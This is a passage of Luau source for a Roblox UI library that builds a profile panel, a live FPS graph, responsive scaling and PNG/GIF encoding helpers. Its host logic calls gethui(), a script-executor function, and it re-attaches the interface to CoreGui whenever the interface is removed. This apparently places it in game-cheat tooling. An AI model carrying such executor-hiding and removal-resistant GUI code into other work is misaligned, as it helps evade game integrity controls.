			Size = UDim2.fromOffset(16, 16),
			ImageColor3 = C.TextGray,
			ZIndex = 154,
			Parent = musicToggleBtn,
		})
		musicToggleBtn.MouseButton1Click:Connect(function()
			if toggleMusic then
				toggleMusic()
			end
		end)
		local identityCard =
			make("Frame", { Position = UDim2.fromOffset(16, 82), Size = UDim2.new(1, -32, 0, 116), BackgroundColor3 = C.Element, ZIndex = 151, Parent = profilePanel })
		corner(identityCard, 11)
		stroke(identityCard, C.Border)
		local avatarHolder = make(
			"Frame",
			{
				AnchorPoint = Vector2.new(0, 0.5),
				Position = UDim2.new(0, 14, 0.5, 0),
				Size = UDim2.fromOffset(76, 76),
				BackgroundColor3 = C.Badge,
				ZIndex = 152,
				Parent = identityCard,
			}
		)
		circle(avatarHolder)
		stroke(avatarHolder, C.Border)
		local avatar = make(
			"ImageLabel",
			{
				Name = "Avatar",
				Image = "",
				BackgroundTransparency = 1,
				Position = UDim2.fromOffset(4, 4),
				Size = UDim2.new(1, -8, 1, -8),
				ScaleType = Enum.ScaleType.Crop,
				ZIndex = 153,
				Parent = avatarHolder,
			}
		)
		circle(avatar)
		local onlineRing = make(
			"Frame",
			{
				AnchorPoint = Vector2.new(1, 1),
				Position = UDim2.new(1, 0, 1, 0),
				Size = UDim2.fromOffset(18, 18),
				BackgroundColor3 = C.Element,
				ZIndex = 154,
				Parent = avatarHolder,
			}
		)
		circle(onlineRing)
		circle((make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(10, 10),
			BackgroundColor3 = NOTIFICATION_STYLES.success.Color,
			ZIndex = 155,
			Parent = onlineRing,
		})))
		make("TextLabel", {
			Text = localPlayer and localPlayer.DisplayName or "Player",
			Font = Enum.Font.GothamBold,
			TextSize = 17,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(105, 22),
			Size = UDim2.new(1, -119, 0, 23),
			ZIndex = 152,
			Parent = identityCard,
		})
		make("TextLabel", {
			Text = localPlayer and ("@" .. localPlayer.Name) or "@unknown",
			Font = Enum.Font.GothamMedium,
			TextSize = 11,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(105, 47),
			Size = UDim2.new(1, -119, 0, 16),
			ZIndex = 152,
			Parent = identityCard,
		})
		local connectedBadge =
			make("Frame", { Position = UDim2.fromOffset(105, 74), Size = UDim2.fromOffset(92, 24), BackgroundColor3 = C.BadgeIdle, ZIndex = 152, Parent = identityCard })
		corner(connectedBadge, 7)
		circle((make("Frame", {
			AnchorPoint = Vector2.new(0, 0.5),
			Position = UDim2.new(0, 9, 0.5, 0),
			Size = UDim2.fromOffset(6, 6),
			BackgroundColor3 = NOTIFICATION_STYLES.success.Color,
			ZIndex = 153,
			Parent = connectedBadge,
		})))
		make("TextLabel", {
			Text = "CONNECTED",
			Font = Enum.Font.GothamBold,
			TextSize = 8,
			TextColor3 = C.TextGray,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(22, 0),
			Size = UDim2.new(1, -27, 1, 0),
			ZIndex = 153,
			Parent = connectedBadge,
		})
		make("TextLabel", {
			Text = "ACCOUNT DETAILS",
			Font = Enum.Font.GothamBold,
			TextSize = 10,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(18, 216),
			Size = UDim2.new(1, -36, 0, 16),
			ZIndex = 152,
			Parent = profilePanel,
		})
		local details = make("Frame", { Position = UDim2.fromOffset(16, 240), Size = UDim2.new(1, -32, 0, 126), BackgroundColor3 = C.Element, ZIndex = 151, Parent = profilePanel })
		corner(details, 11)
		stroke(details, C.Border)
		local function addProfileDetail(index, labelText, valueText)
			local row = make("Frame", { Position = UDim2.fromOffset(0, (index - 1) * 42), Size = UDim2.new(1, 0, 0, 42), BackgroundTransparency = 1, ZIndex = 152, Parent = details })
			make("TextLabel", {
				Text = labelText,
				Font = Enum.Font.GothamMedium,
				TextSize = 10,
				TextColor3 = C.TextDim,
				TextXAlignment = Enum.TextXAlignment.Left,
				BackgroundTransparency = 1,
				Position = UDim2.fromOffset(16, 0),
				Size = UDim2.new(0.46, -16, 1, 0),
				ZIndex = 153,
				Parent = row,
			})
			local vl = make("TextLabel", {
				Text = valueText,
				Font = Enum.Font.GothamMedium,
				TextSize = 11,
				TextColor3 = C.White,
				TextXAlignment = Enum.TextXAlignment.Right,
				TextTruncate = Enum.TextTruncate.AtEnd,
				BackgroundTransparency = 1,
				Position = UDim2.new(0.46, 0, 0, 0),
				Size = UDim2.new(0.54, -16, 1, 0),
				ZIndex = 153,
				Parent = row,
			})
			if index < 3 then
				make("Frame", { Position = UDim2.new(0, 16, 1, -1), Size = UDim2.new(1, -32, 0, 1), BackgroundColor3 = C.Border, ZIndex = 153, Parent = row })
			end
			return vl
		end
		addProfileDetail(1, "USER ID", localPlayer and tostring(localPlayer.UserId) or "N/A")
		addProfileDetail(2, "ACCOUNT AGE", localPlayer and (tostring(localPlayer.AccountAge) .. " days") or "N/A")
		local pingLabel = addProfileDetail(3, "PING", "-- ms")

		local performanceWidth = math.max(236, tonumber(opts.PerformanceWidth) or 266)
		local performanceHeight = math.max(260, tonumber(opts.PerformanceHeight) or 294)
		local panelGap = math.max(8, tonumber(opts.ProfilePanelGap) or 12)
		local performanceOpenPos = UDim2.new(1, -(18 + profileWidth + panelGap), 1, -bottomMargin)
		local performanceClosedPos = UDim2.new(1, performanceWidth + 36, 1, -bottomMargin)

		local performancePanel = make("CanvasGroup", {
			Name = "LivePerformance",
			AnchorPoint = Vector2.new(1, 1),
			Position = performanceClosedPos,
			Size = UDim2.fromOffset(performanceWidth, performanceHeight),
			BackgroundColor3 = C.CardBg,
			GroupTransparency = 1,
			ClipsDescendants = true,
			ZIndex = 149,
			Parent = screenGui,
		})
		corner(performancePanel, 14)
		local performanceHeader = make("Frame", { Size = UDim2.new(1, 0, 0, 56), BackgroundTransparency = 1, ZIndex = 150, Parent = performancePanel })
		make("TextLabel", {
			Text = opts.PerformanceTitle or "LIVE PERFORMANCE",
			Font = Enum.Font.GothamBold,
			TextSize = 12,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(16, 11),
			Size = UDim2.new(1, -94, 0, 17),
			ZIndex = 151,
			Parent = performanceHeader,
		})
		make("TextLabel", {
			Text = "Real-time frame tracker",
			Font = Enum.Font.Gotham,
			TextSize = 9,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(16, 31),
			Size = UDim2.new(1, -94, 0, 13),
			ZIndex = 151,
			Parent = performanceHeader,
		})
		local liveBadge = make(
			"Frame",
			{
				AnchorPoint = Vector2.new(1, 0),
				Position = UDim2.new(1, -14, 0, 14),
				Size = UDim2.fromOffset(58, 20),
				BackgroundColor3 = C.BadgeIdle,
				ZIndex = 151,
				Parent = performanceHeader,
			}
		)
		corner(liveBadge, 6)
		circle((make("Frame", {
			AnchorPoint = Vector2.new(0, 0.5),
			Position = UDim2.new(0, 8, 0.5, 0),
			Size = UDim2.fromOffset(5, 5),
			BackgroundColor3 = NOTIFICATION_STYLES.success.Color,
			ZIndex = 152,
			Parent = liveBadge,
		})))
		make("TextLabel", {
			Text = "LIVE",
			Font = Enum.Font.GothamBold,
			TextSize = 8,
			TextColor3 = C.TextGray,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(19, 0),
			Size = UDim2.new(1, -23, 1, 0),
			ZIndex = 152,
			Parent = liveBadge,
		})
		local fpsSummary =
			make("Frame", { Position = UDim2.fromOffset(14, 58), Size = UDim2.new(1, -28, 0, 56), BackgroundColor3 = C.Element, ZIndex = 150, Parent = performancePanel })
		corner(fpsSummary, 10)
		stroke(fpsSummary, C.Border)
		make("TextLabel", {
			Text = "FPS",
			Font = Enum.Font.GothamBold,
			TextSize = 8,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(12, 8),
			Size = UDim2.new(0.5, -12, 0, 11),
			ZIndex = 151,
			Parent = fpsSummary,
		})
		local currentFpsLabel = make("TextLabel", {
			Text = "--",
			Font = Enum.Font.GothamBold,
			TextSize = 23,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(12, 21),
			Size = UDim2.new(0.5, -12, 0, 28),
			ZIndex = 151,
			Parent = fpsSummary,
		})
		make("TextLabel", {
			Text = "FRAME TIME",
			Font = Enum.Font.GothamBold,
			TextSize = 8,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Right,
			BackgroundTransparency = 1,
			Position = UDim2.new(0.5, 0, 0, 8),
			Size = UDim2.new(0.5, -12, 0, 11),
			ZIndex = 151,
			Parent = fpsSummary,
		})
		local frameTimeLabel = make("TextLabel", {
			Text = "-- ms",
			Font = Enum.Font.GothamMedium,
			TextSize = 12,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Right,
			BackgroundTransparency = 1,
			Position = UDim2.new(0.5, 0, 0, 26),
			Size = UDim2.new(0.5, -12, 0, 18),
			ZIndex = 151,
			Parent = fpsSummary,
		})
		make("TextLabel", {
			Text = "FRAME HISTORY",
			Font = Enum.Font.GothamBold,
			TextSize = 9,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(16, 126),
			Size = UDim2.new(1, -32, 0, 13),
			ZIndex = 150,
			Parent = performancePanel,
		})
		local graphCard = make(
			"Frame",
			{
				Position = UDim2.fromOffset(14, 145),
				Size = UDim2.new(1, -28, 0, 82),
				BackgroundColor3 = C.Element,
				ClipsDescendants = true,
				ZIndex = 150,
				Parent = performancePanel,
			}
		)
		corner(graphCard, 10)
		stroke(graphCard, C.Border)
		local graphPlot = make(
			"Frame",
			{ Position = UDim2.fromOffset(10, 9), Size = UDim2.new(1, -20, 1, -18), BackgroundTransparency = 1, ClipsDescendants = true, ZIndex = 151, Parent = graphCard }
		)
		for i = 1, 2 do
			make(
				"Frame",
				{ Position = UDim2.new(0, 0, i / 3, 0), Size = UDim2.new(1, 0, 0, 1), BackgroundColor3 = C.Border, BackgroundTransparency = 0.35, ZIndex = 151, Parent = graphPlot }
			)
		end
		local fpsSamples = {}
		local graphPixelSize = Vector2.new(math.max(2, math.floor(performanceWidth - 48)), 64)
		local graphImage = make("ImageLabel", {
			Name = "ContinuousFpsLine",
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(0, 0),
			Size = UDim2.fromScale(1, 1),
			ScaleType = Enum.ScaleType.Stretch,
			ResampleMode = Enum.ResamplerMode.Default,
			ZIndex = 153,
			Parent = graphPlot,
		})
		local fpsEditableImage = nil
		local graphSegments = {}
		local editableImageReady = false
		local supportsAA = true
		local function ensureFallback()
			if #graphSegments > 0 then
				return
			end
			graphImage.Visible = false
			for i = 1, 48 - 1 do
				local seg = make("Frame", {
					Name = "FL" .. i,
					AnchorPoint = Vector2.new(0, 0.5),
					Position = UDim2.fromOffset(0, 0),
					Size = UDim2.fromOffset(0, 1),
					BackgroundColor3 = C.White,
					BorderSizePixel = 0,
					Visible = false,
					ZIndex = 153,
					Parent = graphPlot,
				})
				graphSegments[i] = seg
			end
		end
		local ok, ed = pcall(function()
			local img = AssetService:CreateEditableImage({ Size = graphPixelSize })
			graphImage.ImageContent = Content.fromObject(img)
			return img
		end)
		if ok and ed then
			fpsEditableImage = ed
			editableImageReady = true
		else
			ensureFallback()
		end
		local function clearEG()
			if not editableImageReady or not fpsEditableImage then
				return false
			end
			local ok = pcall(function()
				fpsEditableImage:DrawRectangle(Vector2.zero, graphPixelSize, Color3.new(0, 0, 0), 1, Enum.ImageCombineType.Overwrite)
			end)
			if not ok then
				editableImageReady = false
				ensureFallback()
			end
			return ok
		end
		local function drawEGL(a, b)
			if not editableImageReady or not fpsEditableImage then
				return false
			end
			if supportsAA then
				if pcall(function()
					fpsEditableImage:DrawLine(a, b, C.White, 0, Enum.ImageCombineType.Overwrite, Enum.AntiAliasing.Enabled)
				end) then
					return true
				end
				supportsAA = false
			end
			local ok = pcall(function()
				fpsEditableImage:DrawLine(a, b, C.White, 0, Enum.ImageCombineType.Overwrite)
			end)
			if not ok then
				editableImageReady = false
				ensureFallback()
			end
			return ok
		end
		local statsStrip =
			make("Frame", { Position = UDim2.fromOffset(14, 237), Size = UDim2.new(1, -28, 0, 43), BackgroundColor3 = C.Element, ZIndex = 150, Parent = performancePanel })
		corner(statsStrip, 10)
		stroke(statsStrip, C.Border)
		local statValueLabels = {}
		for i, sn in ipairs({ "AVG", "LOW", "HIGH" }) do
			local sc =
				make("Frame", { Position = UDim2.new((i - 1) / 3, 0, 0, 0), Size = UDim2.new(1 / 3, 0, 1, 0), BackgroundTransparency = 1, ZIndex = 151, Parent = statsStrip })
			make("TextLabel", {
				Text = sn,
				Font = Enum.Font.GothamBold,
				TextSize = 8,
				TextColor3 = C.TextDim,
				TextXAlignment = Enum.TextXAlignment.Center,
				BackgroundTransparency = 1,
				Position = UDim2.fromOffset(0, 5),
				Size = UDim2.new(1, 0, 0, 10),
				ZIndex = 152,
				Parent = sc,
			})
			statValueLabels[i] = make("TextLabel", {
				Text = "--",
				Font = Enum.Font.GothamMedium,
				TextSize = 10,
				TextColor3 = C.White,
				TextXAlignment = Enum.TextXAlignment.Center,
				BackgroundTransparency = 1,
				Position = UDim2.fromOffset(0, 19),
				Size = UDim2.new(1, 0, 0, 15),
				ZIndex = 152,
				Parent = sc,
			})
		end
		local function redrawFpsGraph()
			local sc = #fpsSamples
			local ps = graphPlot.AbsoluteSize
			if sc < 2 or ps.X <= 1 or ps.Y <= 1 then
				if editableImageReady then
					clearEG()
				end
				for _, s in ipairs(graphSegments) do
					s.Visible = false
				end
				return
			end
			local gm = 60
			for _, v in ipairs(fpsSamples) do
				gm = math.max(gm, v)
			end
			gm = math.max(30, math.ceil(gm / 30) * 30)
			local den = math.max(sc - 1, 1)
			if editableImageReady and clearEG() then
				local W = graphPixelSize.X
				local H = graphPixelSize.Y
				local uW = math.max(1, W - 2)
				local uH = math.max(1, H - 6)
				for i = 1, sc - 1 do
					if not drawEGL(Vector2.new(1 + ((i - 1) / den) * uW, 3 + (1 - math.clamp(fpsSamples[i] / gm, 0, 1)) * uH), (Vector2.new(1 + (i / den) * uW, 3 + (1 - math.clamp(fpsSamples[i + 1] / gm, 0, 1)) * uH))) then
						break
					end
				end
				if editableImageReady then
					return
				end
			end
			local uH = math.max(1, ps.Y - 8)
			for i, seg in ipairs(graphSegments) do
				if i < sc then
					local x1 = ((i - 1) / den) * ps.X
					local x2 = (i / den) * ps.X
					local y1 = 4 + (1 - math.clamp(fpsSamples[i] / gm, 0, 1)) * uH
					local y2 = 4 + (1 - math.clamp(fpsSamples[i + 1] / gm, 0, 1)) * uH
					local dx = x2 - x1
					local dy = y2 - y1
					local len = math.sqrt(dx * dx + dy * dy)
					seg.Position = UDim2.fromOffset(x1, y1)
					seg.Size = UDim2.fromOffset(len + 2, 1)
					seg.Rotation = math.deg(math.atan2(dy, dx))
					seg.Visible = true
				else
					seg.Visible = false
				end
			end
		end
		local function pushFpsSample(fps)
			fps = math.max(0, fps)
			table.insert(fpsSamples, fps)
			if #fpsSamples > 48 then
				table.remove(fpsSamples, 1)
			end
			local tot = 0
			local lo = math.huge
			local hi = 0
			for _, v in ipairs(fpsSamples) do
				tot = tot + v
				lo = math.min(lo, v)
				hi = math.max(hi, v)
			end
			local avg = #fpsSamples > 0 and tot / #fpsSamples or 0
			local ft = fps > 0 and (1000 / fps) or 0
			currentFpsLabel.Text = tostring(math.floor(fps + 0.5))
			frameTimeLabel.Text = string.format("%.1f ms", ft)
			statValueLabels[1].Text = tostring(math.floor(avg + 0.5))
			statValueLabels[2].Text = tostring(math.floor(lo + 0.5))
			statValueLabels[3].Text = tostring(math.floor(hi + 0.5))
			redrawFpsGraph()
		end
		toggleMusic, closeMusic = buildMusicPlayer({
			screenGui = screenGui,
			profileWidth = profileWidth,
			bottomMargin = bottomMargin,
			panelGap = panelGap,
			toggleBtn = musicToggleBtn,
			toggleIcon = musicToggleIcon,
			conns = musicConns,
			opts = opts,
		})

		local function setProfileVisible(visible, instant)
			profileOpen = visible == true
			if not profileOpen and closeMusic then
				closeMusic(instant)
			end
			local tp = profileOpen and profileOpenPos or profileClosedPos
			local ep = profileOpen and performanceOpenPos or performanceClosedPos
			local tr = profileOpen and 0 or 1
			if instant then
				profilePanel.Position = tp
				profilePanel.GroupTransparency = tr
				performancePanel.Position = ep
				performancePanel.GroupTransparency = tr
			else
				TweenService:Create(profilePanel, PROFILE_TWEEN, { Position = tp, GroupTransparency = tr }):Play()
				TweenService:Create(performancePanel, PROFILE_TWEEN, { Position = ep, GroupTransparency = tr }):Play()
			end
			if windowRef then
				windowRef._profileOpen = profileOpen
			end
			return profileOpen
		end
		if localPlayer then
			task.spawn(function()
				local ok, img = pcall(function()
					return Players:GetUserThumbnailAsync(localPlayer.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size420x420)
				end)
				if ok and avatar and avatar.Parent then
					avatar.Image = img
				end
			end)
		end
		task.spawn(function()
			while screenGui and screenGui.Parent do
				local txt = "N/A"
				local ok, val = pcall(function()
					return Stats.Network.ServerStatsItem["Data Ping"]:GetValue()
				end)
				if ok and type(val) == "number" then
					txt = tostring(math.floor(val + 0.5)) .. " ms"
				end
				if pingLabel and pingLabel.Parent then
					pingLabel.Text = txt
				end
				task.wait(1)
			end
		end)

		windowRef = setmetatable({
			ScreenGui = screenGui,
			Main = main,
			Container = container,
			_logoAsset = logoAsset,
			_hotbar = hotbar,
			_hotbarInner = hotbarInner,
			_content = content,
			_notificationHolder = notificationHolder,
			_notificationOrder = 0,
			_profilePanel = profilePanel,
			_performancePanel = performancePanel,
			_fpsEditableImage = fpsEditableImage,
			_profileKey = profileKey,
			_profileOpen = profileOpen,
			_setProfileVisible = setProfileVisible,
			_connections = {},
			_noDrag = noDrag,
			_tabs = {},
			_activeTab = nil,
			_containerScale = containerScale,
			_uiVisible = true,
			_toggleKey = toggleKey,
			_destroyed = false,
			_brand = brand,
			_sidebar = sidebar,
			_fadeOrig = fadeOrig,
			_isInnerHidden = function()
				return innerHidden
			end,
		}, Window)
		windowRef.Notify = function(s, m)
			return Window.Notify(windowRef, s == windowRef and m or s)
		end
		windowRef.Notification = windowRef.Notify
		if dragConn then
			table.insert(windowRef._connections, dragConn)
		end
		for _, c in ipairs(musicConns) do
			table.insert(windowRef._connections, c)
		end

		local function resolveHost()
			local host
			if typeof(opts.Parent) == "Instance" then
				host = opts.Parent
			else
				pcall(function()
					host = (gethui and gethui()) or game:GetService("CoreGui")
				end)
			end
			if not host then
				host = Players.LocalPlayer:WaitForChild("PlayerGui")
			end
			return host
		end
		local guardConn = screenGui.AncestryChanged:Connect(function(_, parent)
			if parent ~= nil then
				return
			end
			if windowRef and windowRef._destroyed then
				return
			end
			task.defer(function()
				if windowRef and windowRef._destroyed then
					return
				end
				if screenGui.Parent ~= nil then
					return
				end
				pcall(function()
					screenGui.Parent = resolveHost()
				end)
			end)
		end)
		table.insert(windowRef._connections, guardConn)

		local ffc = 0
		local fe = 0
		local fpsConn = RunService.RenderStepped:Connect(function(dt)
			if not screenGui or not screenGui.Parent then
				return
			end
			ffc = ffc + 1
			fe = fe + dt
			if fe >= 0.25 then
				pushFpsSample(ffc / fe)
				ffc = 0
				fe = 0
			end
		end)
		table.insert(windowRef._connections, fpsConn)
		local pkConn = UserInputService.InputBegan:Connect(function(input, gp)
			if not loadingComplete or gp or UserInputService:GetFocusedTextBox() then
				return
			end
			if input.KeyCode == profileKey and Library._windowObjects[#Library._windowObjects] == windowRef then
				windowRef:ToggleProfile()
			end
		end)
		table.insert(windowRef._connections, pkConn)
		if toggleKey then
			local tkConn = UserInputService.InputBegan:Connect(function(input, gp)
				if not loadingComplete or gp or UserInputService:GetFocusedTextBox() then
					return
				end
				if input.KeyCode == toggleKey then
					windowRef:ToggleUI()
				end
			end)
			table.insert(windowRef._connections, tkConn)
		end

		local function ensureScale(inst)
			if not inst then
				return nil
			end
			return inst:FindFirstChildOfClass("UIScale") or make("UIScale", { Scale = 1, Parent = inst })
		end
		local musicPanel = screenGui:FindFirstChild("MusicPlayer")
		local scaleList = {}
		for _, inst in ipairs({ profilePanel, performancePanel, musicPanel, burgerButton }) do
			local us = ensureScale(inst)
			if us then
				table.insert(scaleList, us)
			end
		end
		local userScale = tonumber(opts.Scale) or 1
		local function applyResponsiveScale()
			local cam = Workspace.CurrentCamera
			local vp = (cam and cam.ViewportSize) or Vector2.new(1280, 720)
			local s = 1
			if isMobile then
				local sx = (vp.X * 0.96) / math.max(1, containerW)
				local sy = (vp.Y * 0.90) / math.max(1, containerH)
				s = math.clamp(math.min(sx, sy, 1), 0.4, 1)
			end
			s = s * userScale
			containerScale.Scale = s
			for _, us in ipairs(scaleList) do
				us.Scale = s
			end
		end
		applyResponsiveScale()
		local cam = Workspace.CurrentCamera
		if cam then
			table.insert(windowRef._connections, cam:GetPropertyChangedSignal("ViewportSize"):Connect(applyResponsiveScale))
		end

		local uiHidden = false
		local function setUIVisible(v)
			v = (v ~= false)
			uiHidden = not v
			container.Visible = v
			hotbar.Visible = v and not minimized
			if burgerButton then
				burgerButton.Visible = v and minimized
			end
			windowRef._uiVisible = v
			return v
		end
		windowRef._setUIVisible = setUIVisible

		if isMobile then
			local fab = make("TextButton", {
				Name = "OxidelibMobileToggle",
				Text = "",
				AutoButtonColor = false,
				AnchorPoint = Vector2.new(0, 0),
				Position = UDim2.fromOffset(14, 14),
				Size = UDim2.fromOffset(46, 46),
				BackgroundColor3 = C.CardBg,
				ZIndex = 60,
				Parent = screenGui,
			})
			corner(fab, 12)
			stroke(fab, C.Border)
			make("ImageLabel", {
				Image = logoAsset,
				BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromScale(0.5, 0.5),
				Size = UDim2.fromOffset(26, 26),
				ScaleType = Enum.ScaleType.Fit,
				ZIndex = 61,
				Parent = fab,
			})
			local fabDrag = makeDraggable(fab, {})
			if fabDrag then
				table.insert(windowRef._connections, fabDrag)
			end
			local downPos
			fab.InputBegan:Connect(function(input)
				if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
					downPos = input.Position
				end
			end)
			fab.InputEnded:Connect(function(input)
				if not ((input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1) and downPos) then
					return
				end
				local moved = (input.Position - downPos).Magnitude
				downPos = nil
				if moved < 8 then
					setUIVisible(uiHidden)
				end
			end)
		end

		windowRef._focusGlowOn = opts.FocusGlow ~= false
		local glow = make("Frame", {
			Name = "FocusGlow",
			Size = windowSize,
			BackgroundTransparency = 1,
			Visible = false,
			ZIndex = 1,
			Parent = container,
		})
		local glowScale = make("UIScale", { Scale = 1, Parent = glow })
		local rings = {}
		for i, ring in ipairs({ { 1.5, 0.15 }, { 4, 0.7 }, { 8, 0.83 }, { 13, 0.9 }, { 20, 0.95 } }) do
			local holder = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ZIndex = 1, Parent = glow })
			corner(holder, 12)
			local line = make("UIStroke", {
				Color = C.Accent,
				Thickness = ring[1],
				Transparency = 1,
				ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
				Parent = holder,
			})
			line:SetAttribute("Theme_Color", nil)
			rings[i] = { stroke = line, strength = 1 - ring[2] }
		end
		local level, t, color = 0, 0, nil
		table.insert(
			windowRef._connections,
			RunService.RenderStepped:Connect(function(dt)
				local want = (windowRef._focusGlowOn and screenGui.Enabled and container.Visible and main.Visible) and 1 or 0
				level = level + (want - level) * math.min(1, dt * (want > level and 12 or 6))
				if want == 0 and level < 0.01 then
					level = 0
					if glow.Visible then
						glow.Visible = false
					end
					return
				end
				glow.Visible = true
				glowScale.Scale = mainRevealScale.Scale
				local now = C.Accent
				if now ~= color then
					color = now
					rings[1].stroke.Color = now:Lerp(Color3.new(1, 1, 1), 0.35)
					for i = 2, #rings do
						rings[i].stroke.Color = now
					end
				end
				t = t + dt
				local breathe = 0.85 + 0.15 * math.sin(t * 2.4)
				for i, ring in ipairs(rings) do
					ring.stroke.Transparency = 1 - ring.strength * level * (i == 1 and 1 or breathe)
				end
			end)
		)

		table.insert(Library._windowObjects, windowRef)
		if opts.Visible == false then
			screenGui.Enabled = false
		end

		if loader then
			task.defer(function()
				while not loader.motionDone and screenGui.Parent and os.clock() < loader.deadline do
					RunService.Heartbeat:Wait()
				end
				if not screenGui.Parent then
					return
				end
				main.Visible = true
				hotbar.Visible = true
				TweenService:Create(mainRevealScale, TweenInfo.new(0.46, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), { Scale = 1 }):Play()
				if loader.layer.Parent then
					loader.finish()
				end
				if not screenGui.Parent then
					return
				end
				loadingComplete = true
			end)
		end

		if opts.Background ~= nil and opts.Background ~= "" then
			task.spawn(function()
				windowRef:SetBackground(opts.Background, opts.BackgroundSettings)
			end)
		end

		return windowRef
	end

	BG.CACHE_VERSION = 1

	BG.crcTable = {}
	for n = 0, 255 do
		local c = n
		for _ = 1, 8 do
			if bit32.band(c, 1) == 1 then
				c = bit32.bxor(0xEDB88320, bit32.rshift(c, 1))
			else
				c = bit32.rshift(c, 1)
			end
		end
		BG.crcTable[n + 1] = c
	end

	function BG.writeBE32(b, at, v)
		buffer.writeu8(b, at, bit32.band(bit32.rshift(v, 24), 255))
		buffer.writeu8(b, at + 1, bit32.band(bit32.rshift(v, 16), 255))
		buffer.writeu8(b, at + 2, bit32.band(bit32.rshift(v, 8), 255))
		buffer.writeu8(b, at + 3, bit32.band(v, 255))
	end

	function BG.crc32(b, first, last, pause)
		local T, band, bxor, rshift, readu8 = BG.crcTable, bit32.band, bit32.bxor, bit32.rshift, buffer.readu8
		local c = 0xFFFFFFFF
		local i = first
		while i <= last do
			local stop = math.min(i + 65535, last)
			for j = i, stop do
				c = bxor(T[band(bxor(c, readu8(b, j)), 255) + 1], rshift(c, 8))
			end
			i = stop + 1
			if pause then
				pause()
			end
		end
		return bxor(c, 0xFFFFFFFF)
	end

	function BG.encodePng(w, h, px, pause)
		local readu8 = buffer.readu8
		local rowLen = w * 4 + 1
		local rawLen = rowLen * h
		local raw = buffer.create(rawLen)
		for y = 0, h - 1 do
			buffer.copy(raw, y * rowLen + 1, px, y * w * 4, w * 4)
		end
		local a, b = 1, 0
		local i = 0
		while i < rawLen do
			local stop = math.min(i + 65536, rawLen) - 1
			for j = i, stop do
				a += readu8(raw, j)
				b += a
			end
			a %= 65521
			b %= 65521
			i = stop + 1
			if pause then
				pause()
			end
		end

		local blocks = math.max(1, math.ceil(rawLen / 65535))
		local zLen = 2 + rawLen + blocks * 5 + 4
		local out = buffer.create(8 + 25 + 12 + zLen + 12)
		buffer.writestring(out, 0, "\137PNG\r\n\26\n")
		BG.writeBE32(out, 8, 13)
		buffer.writestring(out, 12, "IHDR")
		BG.writeBE32(out, 16, w)
		BG.writeBE32(out, 20, h)
		buffer.writeu8(out, 24, 8)
		buffer.writeu8(out, 25, 6)
		BG.writeBE32(out, 29, BG.crc32(out, 12, 28))
		BG.writeBE32(out, 33, zLen)
		buffer.writestring(out, 37, "IDAT")
		local p = 41
		buffer.writeu8(out, p, 0x78)
		buffer.writeu8(out, p + 1, 0x01)
		p += 2
		local off = 0
		for blk = 1, blocks do
			local n = math.min(65535, rawLen - off)
			buffer.writeu8(out, p, blk == blocks and 1 or 0)
			buffer.writeu16(out, p + 1, n)
			buffer.writeu16(out, p + 3, bit32.bxor(n, 0xFFFF))
			p += 5
			buffer.copy(out, p, raw, off, n)
			p += n
			off += n
		end
		BG.writeBE32(out, p, bit32.bor(bit32.lshift(b, 16), a))
		p += 4
		BG.writeBE32(out, p, BG.crc32(out, 37, p - 1, pause))
		p += 4
		BG.writeBE32(out, p, 0)
		buffer.writestring(out, p + 4, "IEND")
		BG.writeBE32(out, p + 8, 0xAE426082)
		return buffer.tostring(out)
	end

	function BG.skipSubBlocks(src, pos, len)
		while pos < len do
			local n = buffer.readu8(src, pos)
			pos += 1
			if n == 0 then
				break
			end
			pos += n
		end
		return pos
	end

	function BG.countGifFrames(src, pos)
		local len, n = buffer.len(src), 0
		while pos < len do
			local block = buffer.readu8(src, pos)
			pos += 1
			if block == 0x21 then
				pos = BG.skipSubBlocks(src, pos + 1, len)
			elseif block == 0x2C then
				if pos + 9 > len then
					break
				end
				local pk = buffer.readu8(src, pos + 8)
				pos += 9
				if bit32.band(pk, 0x80) ~= 0 then
					pos += bit32.lshift(1, bit32.band(pk, 7) + 1) * 3
				end
				pos = BG.skipSubBlocks(src, pos + 1, len)
				n += 1
			else
				break
			end
		end
		return n
	end

	function BG.interlaceRows(h)
		local rows, n = table.create(h), 0
		for _, pass in ipairs({ { 0, 8 }, { 4, 8 }, { 2, 4 }, { 1, 2 } }) do
			for y = pass[1], h - 1, pass[2] do
				n += 1
				rows[n] = y
			end
		end
		return rows
	end

